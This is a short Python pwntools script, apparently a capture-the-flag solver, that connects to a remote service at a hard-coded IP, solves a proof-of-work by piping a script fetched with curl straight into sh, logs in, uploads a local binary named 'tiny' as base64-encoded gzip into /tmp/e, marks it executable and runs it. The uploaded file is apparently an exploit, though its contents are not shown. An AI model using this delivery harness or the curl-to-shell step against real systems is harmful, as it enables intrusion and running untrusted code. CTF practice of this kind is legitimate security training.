#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

with open("tiny", "rb") as f:
    data = f.read()

compressed = gzip.compress(data, 9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Size: {len(data)} -> {len(encoded)} b64")

io = remote(HOST, PORT)

io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

io.recvuntil(b"login: ", timeout=120)
io.sendline(b"ctf")
io.recvuntil(b"$ ")
log.info("Logged in")

# Quick transfer
io.sendline(f"echo '{encoded}' | base64 -d | gunzip > /tmp/e && chmod +x /tmp/e".encode())
io.recvuntil(b"$ ")

io.sendline(b"ls -la /tmp/e")
result = io.recvuntil(b"$ ")
log.info(result.decode())

io.sendline(b"/tmp/e 2>&1")

output = io.recvuntil(b"$ ", timeout=60)
print("\n" + "="*60)
print(output.decode(errors='ignore'))
print("="*60)

io.close()
